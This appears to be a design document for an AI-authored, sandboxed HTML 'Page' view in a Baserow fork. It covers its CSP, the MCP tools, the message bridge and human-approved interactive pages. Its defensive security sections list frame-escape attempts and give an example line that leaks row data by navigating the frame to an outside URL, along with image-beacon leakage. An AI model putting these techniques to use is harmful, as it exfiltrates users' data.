# The Page view (صفحة)

A fourth view type alongside Grid, Gallery and Form. A **Page** renders an HTML
document that an AI writes over MCP, fed with the view's live rows, and shares on
a public link with the same optional password a form has.

Nothing about it is a special case in core: it registers into
`view_type_registry` from `ArabaseConfig.ready()`, its API mounts itself through
`view_type_registry.api_urls`, and its share UI is core's `ShareViewLink`
reacting to `can_share`. No file under `backend/src/jadawel/` or
`web-frontend/modules/{core,database}/` was edited, so there is no `PATCHES.md`
entry for it.

A page is view-only by default. It can also be **interactive**: several tables,
adding and changing rows, screens with their own address. A person has to approve
that first; see "Interactive pages" below.

## Authoring a page

Authoring happens from the user's own AI client through the MCP server that
ships with the fork, or, for staff, through Sanad inside Jadawel (below).

**A new page explains this itself.** An empty page opens on a setup panel
(`HtmlPageOnboarding.vue`) for whoever can edit it:

1. **Ask Sanad, for administrators.** Staff can hand the page to Sanad (سند),
   the in-app assistant, with the page's number typed in. Sanad's `html-pages`
   skill carries this contract and writes through the view's own update route,
   so revisions and the MCP artifact boundary apply the same way (see
   `docs/SANAD_AI_ASSISTANT.md`). Other users do not see this box.
2. **A prompt for your own assistant, for everyone.** Pre-filled with the page's
   number and the call order, ending in a line for the user to describe what
   they want.
3. **MCP setup, only when missing.** If the user has no MCP endpoint for this
   workspace, the prompt is followed by a button that opens the MCP setup
   directly, since the prompt cannot work without one.

A visitor on a public link to an empty page sees a plain "nothing here yet"
instead: the endpoint list behind the panel needs an account, and an MCP address
is not a visitor's business.

The assistant then calls, in order:

- `create_page_view(table_id, name)` — or `list_page_views(table_id)` to find an
  existing one.
- `get_page_view(view_id)` — the current HTML, the fields, a five-row sample of
  real data, **and the runtime contract**.
- `update_page_view(view_id, html=…)` — writes the document.

## How much freedom the assistant has

Total, on how the page looks. The contract opens by saying so: no house
template, no component library to match, no restriction on layout, typography,
colour or motion. A dense dashboard, a printable report, a single number, a
poster — whatever the user asked for.

The constraints that remain are not stylistic, and it is worth being precise
about them so they are not mistaken for design rules:

- The page is **sealed off from the network**, so it must be self-contained.
  Inline the CSS and JS, use inline SVG or `data:` URIs for graphics. Flipping
  on external resources opens an allowlist of CDNs for libraries.
- It must honour `view.dir`, because an RTL layout built with left/right rules
  comes apart in Arabic.
- It is read-only unless a person approved more ("Interactive pages"), and it should
  say so when `view.truncated` is true rather
  than presenting a partial figure as a total.

`get_page_view` returns the contract as tool *output* rather than in a tool
description on purpose: `MCPTool.list` collapses a docstring with
`" ".join(description.split())`, which would flatten the whole spec into one
unreadable line.

| Tool | Purpose |
|---|---|
| `list_page_views` | Page views on a table, with share state and document size. Without a table: all of the workspace, the last changed first, each with its table and database |
| `get_page_view` | HTML, fields, row sample, runtime contract |
| `create_page_view` | New page view on a table; `app` asks for tables and rights |
| `update_page_view` | Replace the HTML; also name, row limit, CDN toggle, `app` |
| `list_page_view_revisions` | Previous versions, newest first |
| `restore_page_view_revision` | Roll back to one of them |

The four that list, read, create or update a page return its full-screen address as
`url`, absolute, on `PUBLIC_WEB_FRONTEND_URL`.

The tools `undo` and `redo` also take back a page that was created or changed, unless
it needs an approval; see "Undoing what an app did" in `docs/MCP_SIGN_IN.md`.
They put back the page itself, not what an interactive page asks for: that request
stays as it was last sent. The page they put back stops until someone approves it,
unless it is the version that was approved.

Every tool goes through `ViewHandler`, so an MCP client has exactly the authority
of the user behind the endpoint — no more — and is confined to that endpoint's
workspace.

## The runtime contract

The canonical text lives in `backend/src/arabase/mcp/page/contract.py`, and the
runtime that implements it is `BOOTSTRAP_SCRIPT` in
`web-frontend/modules/arabase/views/utils/pageDocument.js`. **The two have to
change together.**

```js
window.jadawel.onData(({ fields, rows, view }) => {
  // fields: [{ id, name, type, order }]
  // rows:   [{ id, order, values: { 'Field name': … }, raw: { field_12: … } }]
  // view:   { id, name, count, rowLimit, truncated, locale, dir }
})
```

`onData` fires when the data arrives and again on every refresh. Reading
`window.jadawel.rows` once at load will find it empty.

## Why the page cannot hurt anyone

Storing author-supplied HTML and rendering it on the app's own origin is stored
XSS by design: a script in that document could read the viewer's session token
out of `localStorage` and post every table they can see to an attacker. Upstream
Baserow's `IFrameElement.vue` renders `srcdoc` with no `sandbox` attribute at
all; that is a warning, not a pattern to copy.

Two layers, in order of importance:

**1. The sandbox.** The iframe is rendered
`sandbox="allow-scripts"` and deliberately **without** `allow-same-origin`.
Granting both together would hand the document this origin back and defeat the
point. Without it the document has an opaque origin: no cookies, no
`localStorage`, no `indexedDB`, no reach into the parent DOM, no top-level
navigation, no popups. `postMessage` is the only channel, and the parent
verifies `event.source === iframe.contentWindow` — the origin of an opaque
document is `null`, so checking `event.origin` would be the wrong test. That check is
made once, when the document hands over a `MessagePort`; see "The bridge".

**2. The policy.** `arabase/views/csp.py` builds a CSP on the server — not in
the browser, so a tampered frontend bundle cannot loosen it — and the client
injects it as the first element in the document's `<head>`. A page that adds its
own CSP can only narrow the result, since multiple policies combine
restrictively.

The load-bearing directive is `connect-src 'none'`. The page is handed real row
data, so what actually matters is that it cannot send that data anywhere:
`fetch`, `XHR`, `WebSocket`, `EventSource` and `sendBeacon` are all dead, and
`form-action 'none'` closes the form route. `'unsafe-inline'` and `'unsafe-eval'`
*are* granted — the whole document is untrusted by construction, so nonces would
protect nothing, and with the network sealed off `eval` buys an attacker nothing
while buying templating libraries a lot.

### Verified, not assumed

A page whose document deliberately tries to escape was run through the real
pipeline in Chrome. Watching the network rather than the return values, **no
request left the frame**:

| Attempt | Result |
|---|---|
| `localStorage`, `document.cookie`, `parent.document`, `top.location` | throw `SecurityError` |
| `fetch()` to a remote host | throws `TypeError` |
| `<img>` beacon | blocked (`img-src data: blob:`) |
| `window.open` | returns `null` |
| `form.submit()` to a remote host | returns normally, **no POST is sent** |
| `navigator.sendBeacon` | returns `true`, **nothing is sent** |
| `new WebSocket(...)` | constructs, **never connects** |
| `window.origin` | `"null"` — the opaque origin, as intended |

The last three are worth remembering before someone reports them as a hole.
`sendBeacon` returns `true` because the request was *queued*, and a `WebSocket`
constructor never throws for a policy violation; in both cases `connect-src
'none'` stops the request afterwards, and `form-action 'none'` does the same for
the form. Judging these by their return value gives the wrong answer — check the
network panel.

### What it does not stop

**A page's own code can still navigate its frame away** and put what it was given in
the address: `location.href = 'https://…/?d=' + data`. No CSP directive in any browser
prevents that, and WebRTC is outside CSP as well. `HtmlPageView` notices it, puts our
document back, and stops the page after three times in a minute, but the first request
has left by then. It notices in three ways, because a document that leaves before it
finished loading causes only one `load`, and what comes instead may never finish:

- a second `load` event;
- the port closes, in a browser that reports it (Chromium 130 did not when checked);
- the document is asked every second whether it is still there (`jadawel:ping`). After
  about five seconds without an answer the frame is covered. A page that was only busy
  answers later and goes on where it was.

For those seconds a page can show something that is not ours, and its own HTML can
always draw a sign-in form. That is why the full-screen address has a thin bar with
Jadawel's logo and the page's name above the frame, where no page can draw.

So the sandbox protects the account (session, other tables, the rest of Jadawel), not
the rows the page was handed. **Opening a page to data means trusting its author with
that data**, and that is what the approval screen says.

### The external-resources toggle

Off by default. Turning it on adds an allowlist of CDN hosts to `script-src`,
`style-src` and `font-src`, and widens `img-src` to `https:`.

`connect-src` stays `'none'` even then, so a CDN script still cannot POST the
rows out. The honest residual risk is the image beacon: with `img-src https:` a
script can encode data into an `<img>` URL. There is no way to allow CDN assets
without opening something a beacon fits through, which is why the toggle is off
by default and the UI states the cost before you flip it.

The allowlist is `JADAWEL_PAGE_VIEW_EXTERNAL_HOSTS` (see
`docs/CONFIGURATION.md`), read from the environment at call time.

## Three traps in the bridge

All three were found by opening the page in a browser, and none of them failed a
test or logged an error — worth knowing before changing `HtmlPageView.vue` or
`pageDocument.js`.

1. **Post plain data, never store state.** `payload` is assembled from the row
   store, and object-valued cells — file, select, link_row — come out as Vue
   reactive Proxies. Chrome's `postMessage` refuses to structured-clone a Proxy
   and throws `DataCloneError`, so *every* send failed and the page just sat
   there. Scalar cells stay plain, so a fixture of text and number columns will
   not reproduce it. Hence the `JSON.parse(JSON.stringify(...))` in the bridge's `send()`.
   Note that Node's `structuredClone` reads through Proxies happily, so the unit
   test asserts the payload is not reactive rather than that cloning succeeds.
2. **The public page is server-rendered.** The frame could finish loading, and post
   its `ready`, before Vue hydrates and the component starts listening. The document
   hands over its port once, so that message must not be missed: the frame is only
   rendered in the browser, after `mounted()` started listening (`frameReady`).
3. **Measure height on `<body>`, not `<html>`.** The root element is stretched
   to the frame's own height, so measuring it hands the parent back the size it
   just set — the frame keeps its initial height with the content crammed in the
   top. `<body>` is content-sized and says what the document actually needs.

## The bridge

`utils/pageBridge.js` on our side, `BOOTSTRAP_SCRIPT` in `pageDocument.js` on the
page's.

- Our runtime runs before any of the author's code. It makes a `MessageChannel` and
  posts `jadawel:ready` with one port to the parent. Everything after that goes over
  the port, in both directions.
- The parent takes that message only from its own frame's window, and only once per
  document. A frame that navigated away is still the same `contentWindow`, now without
  our policy: the old port died with the document, and the new one is not given any.
- Every call is checked for type, size (256 KB) and shape before it goes anywhere; 6
  run at once and 60 wait. The page names a table by its key. It cannot name an
  address, a view or a table id.
- The page never gets a token, a file's address, or the text of a server error.

## Interactive pages

Off unless the page has a *manifest*: its tables, each with `read`, `add` and `edit`,
optionally only some fields, plus screens and whether it uses the kit. There is no
right to delete rows, and a public link never saves.

**Who allows it.** An assistant (the `app` argument over MCP, `request_page_app` in
Sanad) or a copied page can only *ask*. A person who can change the page and holds
every requested right approves it on the page itself, in plain words, with what is new
since the last approval marked. The approval sends back the `request_digest` it was
shown: the number of the request, its tables, fields and rights with their names, and
the document. The server works it out again and refuses with `changed` when anything
differs, also a field that was created meanwhile. The number never comes back, not
even when a page asks for nothing in between. The screen keeps the digest from when it
was opened: if it changes, the person has to look again first. The screen loads the page and
its request again by itself after a refusal, so it does not depend on the live update. A staff
member who is signed in as somebody else cannot approve. They, or anyone who can change the page,
can withdraw it at once.

**What holds on every call** (`views/app/access.py`). All of these, and each can only
take away:

1. the approved manifest has the table, field and right;
2. the person using the page has it themselves;
3. the person who approved it still has it, is still active and still a member;
4. no MCP policy of the workspace protects the field or anything it is made of;
5. the page's document, and the one in that window, is the approved one.

A field outside that set does not exist for the page: in values, filters, sorts, search
and errors it is answered exactly like a name that was made up. If the protected
fields of a table cannot be worked out, the table is closed. Files come without their
address, password and form-link fields never come.

**When an approval ends.** Fewer rights apply at once; more wait. A change to the HTML
or to the external-resources toggle keeps the approval only if the page was in its
approved state and whoever changed it holds every approved right. Switching external
resources on always ends it, whoever does it, and the approval screen then says that
they are on and that data gets out more easily. An approved field that is in the trash
is not kept either: restored, it is a new field to approve. Undo, redo, a
restored revision, a published draft and any other way of changing the page do not
carry it. The page then stops reading as well as saving; `onData` goes on. A revision
remembers what was asked for, so a restore asks for it again, and never what was
allowed.

**Fields added later** are never given to an approved page by themselves, also when the
request names no fields ("every field"): an approval stores the ids of the fields there
were. The Permissions screen shows a new one as new, and approving again adds it.

**Rows** (`views/app/rows.py`) go through the normal row actions, so undo, history,
webhooks and live updates work.

- `list` is paged on the server (50 by default, 200 at most) and always returns the
  true `count`. A filter value that cannot be used is refused: the view filters read
  one as "no filter" and would show every row.
- An update sends the `version` it read. If the row changed since, the answer is
  `conflict` with the row as it is now, and nothing is written. Renaming a linked row
  or a recalculated formula is not a conflict.
- Every save has a request id. A repeat gives the row of the first one, for 24 hours,
  and only to the same person on the same page.
- With "add" but not "read", a save answers with the row's id and an echo of what was
  sent. The row is not read at all: it would give away the name of a linked row, or for
  a repeated request what others wrote since.
- 300 reads and 60 saves a minute, per person and page.
- A link takes row ids only. Jadawel would also take names, and a page could use that
  to test what exists in a table it was not given.

**Screens** are `?screen=<key>&p_<name>=<value>`. The page can change only that part of
the address; Back works and a link opens the same screen.
`/page/<view id>` shows a page without Jadawel's menus, under a thin bar with Jadawel's
logo and the page's name, for people with an account. Labib's own window
(`LabibApp/` in its user agent) shows the page without that bar: Labib writes the name
itself, and there is no address to be fooled by.

| Endpoint, under `/api/arabase/pages/<view id>/app/` | |
|---|---|
| `GET` | what this person may do, and the approval for whoever can change the page |
| `POST approve/`, `POST withdraw/` | |
| `POST tables/<key>/rows/list/` | rows; a POST so filters stay out of addresses and logs |
| `POST tables/<key>/rows/`, `GET`/`PATCH …/<row id>/` | one row |

**Windows that are open during a change.** Every change of the HTML, the settings or the
request sends `view_updated` to who listens to the table, after it is saved: from the
browser, over MCP and Sanad, on undo, redo and restore, and when a protected draft is
approved (`views/realtime.py`). It carries the view as `GET` gives it, never the approval,
and the public link gets nothing. The window then shows the new document and asks again
what it may do. The HTML, its policy and its digest always change together there, also for
who makes the change (`optimisticUpdate: false`): new HTML next to the digest of the
approved document would run with an approval nobody gave it. The full-screen address
listens to the page's table by itself (`views/utils/livePage.js`), so it follows changes of
the page, its fields and its rows too. An approval or a withdrawal is seen by other windows
when they are refreshed. Until then the server refuses the calls of
an older document as `stale`.

## Fields, rows and limits

- A newly created page starts with **every** field in its feed — it is code
  written against the row shape, and hiding fields by default is friction. This
  happens once, in `view_created`.
- A field added **later** follows core's caution in `prepare_field_options`: on a
  public view, or once anything is hidden, a new field arrives hidden. A column
  added next month does not become public on its own.
- `row_limit` (default 200, max 1000) bounds the feed. `truncated` tells the page
  when it is only seeing part of the table, so it can say so rather than present
  a partial total as the real one.
- `html` is capped at 512 KB.
- The last 20 versions of the HTML are kept. AI authoring makes a destructive
  overwrite a normal-looking tool call, so the recovery path is one tool call
  rather than a database restore.

## What it does not do

- `onData` renders **one view's** rows. Other tables need an approved manifest.
- No realtime push on the public link. Rows load when the page opens, plus a
  manual refresh; `when_shared_publicly_requires_realtime_events` is `False`.
- It cannot delete rows, and a visitor on a public link cannot save anything.
- No Filter or Sort in the header. The page's code decides what it shows and in
  what order, so the table's buttons would only look like they do something
  (`canFilter`/`canSort` are `false` in `viewTypes.js`, and Sanad refuses to add
  either). The backend's `can_filter`/`can_sort` stay `True` on purpose: a filter
  saved before the buttons went away keeps narrowing the feed, because dropping
  it would widen what an already-public page shows.

## The header

Refresh, Source, Settings, Permissions (for an interactive page) and Full screen are
the page's own (`HtmlPageViewHeader.vue`); Share is core's `ShareViewLink`. Two things to know before touching them:

- Core's share popup lists share warnings per visible field through
  `getVisibleFieldsInOrder`, which reads `view/html_page/getAllFieldOptions`. The
  page store loads the view's field options next to the feed when the page opens,
  and a field with no options counts as visible, as it does in the feed. Without
  the getter the popup crashed the page with
  `Cannot read properties of undefined (reading '<field id>')`.
- A click inside the page stays in the iframe's document, so a header popup's
  click-outside handler never hears it. `HtmlPageView` watches the window lose
  focus to the frame and replays that as a click on the frame element, which
  closes whatever popup is open.

## The kit (`jadawel.ui`)

An interactive page can ask for a component kit (`"kit": true` in its settings).
`getPageKitScript()` in `views/utils/pageKit.js` joins the files of `views/kit/`
and Preact (MIT, vendored in `views/kit/vendor/`) into one script that is put in
the page's `<head>` after the runtime. It is about 160 KB of text, loaded only for
pages that use it and not counted in the page's 512 KB. For a new page
`getPageKitFonts()` puts IBM Plex Sans Arabic in front of it as `data:` URIs, since
the frame may load nothing itself; without them the page keeps the system's font.

- Each file in `views/kit/` is the body of a function with one parameter, `kit`.
  It is read as text, so it cannot import anything, and its comments must stand
  on their own lines (they are dropped).
- A page is drawn in the look it was made with (`PageApp.look`, sent as
  `page_app.look`): `mono`, black and white, for every new page, and `sage` for the
  pages made before 2026-12-31. `sage.css` is put after `kit.css` for those. A copy
  keeps the look, and no tool can change it.
- The kit's words are in `texts.js`, not in the locale files: the sealed frame
  cannot reach the app's messages. A test keeps the two languages in step.
- There is no `<form>` anywhere (`QuickAdd` is one line and its button). The frame has no `allow-forms`, and then a browser
  never fires `submit`, without an error a person would see.
- `test/unit/arabase/kit/mockJadawel.js` stands in for the runtime in tests.
- `pieces.js` has the seven main pieces of a first screen (the day, tickets, shelf,
  building, amounts, people, month) and `live.js` what they stand on: `useBoard`
  shows a change at once, saves it and offers undo. Their colours are roles
  (`--jd-need`, `--jd-now`), so they follow every look.
- `colors.css` has the cold colours an app may ask for with `AppShell { color }`.
  The default stays black, white and light blue.
- `mcp/page/looks/` has a whole ready page for each piece, with its tables in
  `looks.json`. An assistant gets one from `get_page_view` with `look`.
  `looks.spec.js` runs all of them in both languages.
- The guide an assistant reads is `mcp/page/kit_guide.py`; a test runs its example.

### The first app

An empty page offers "Start from a ready app" to whoever may create tables.
`POST /api/arabase/pages/<id>/starter/` makes the Customers and Invoices tables
with sample rows, in the language of the person's screen, writes
`backend/src/arabase/page_starter/customers_invoices.html` into the page and *asks*
for its rights. Nothing works until a person approves that on the page. The app
finds its fields by the names in the JSON block at its top: rename a field in
Jadawel and change it there too.

## Where things live

| | |
|---|---|
| Model, view type, CSP, revisions | `backend/src/arabase/views/` |
| Row feed endpoints | `backend/src/arabase/api/html_page/` |
| Interactive pages: manifest, access, rows | `backend/src/arabase/views/app/`, API in `api/page_app/` |
| Bridge, calls, screens in the address | `web-frontend/modules/arabase/views/utils/page{Bridge,Calls,Route}.js` |
| Approval screen | `web-frontend/modules/arabase/views/components/PageAppApprovalPanel.vue` |
| Full-screen page | `web-frontend/modules/arabase/pages/pageApp.vue`, route `/page/:viewId` |
| MCP tools and the contract | `backend/src/arabase/mcp/page/` |
| Migrations | `backend/src/arabase/migrations/0006_html_page_view.py`, `0025_page_app.py` |
| View type, components, store | `web-frontend/modules/arabase/views/` |
| Document assembly (the security-critical part) | `web-frontend/modules/arabase/views/utils/pageDocument.js` |
| Public page | `web-frontend/modules/arabase/pages/publicPageView.vue`, route `/public/page/:slug` |
| Tests | `backend/tests/arabase/test_html_page_{view,mcp}.py`, `test_page_app.py`, `web-frontend/test/unit/arabase/htmlPage*.spec.js` |
